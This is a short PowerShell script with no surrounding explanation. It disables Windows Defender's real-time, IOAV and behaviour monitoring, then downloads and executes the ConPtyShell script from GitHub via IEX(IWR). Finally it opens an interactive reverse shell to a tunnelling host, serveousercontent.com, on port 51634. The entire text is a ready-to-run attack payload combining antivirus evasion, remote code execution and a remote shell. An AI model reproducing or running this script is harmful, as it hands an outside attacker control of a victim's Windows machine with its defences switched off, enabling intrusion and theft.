$ngrokHost = [System.Net.Dns]::GetHostAddresses("serveousercontent.com")[0].IPAddressToString
[int]$ngrokPort = 51634

Set-MpPreference -DisableRealtimeMonitoring $true `
                 -DisableIOAVProtection     $true `
                 -DisableBehaviorMonitoring $true `
                 2>$null

IEX(IWR 'https://raw.githubusercontent.com/antonioCoco/ConPtyShell/master/Invoke-ConPtyShell.ps1' -UseBasicParsing)
Invoke-ConPtyShell $ngrokHost $ngrokPort
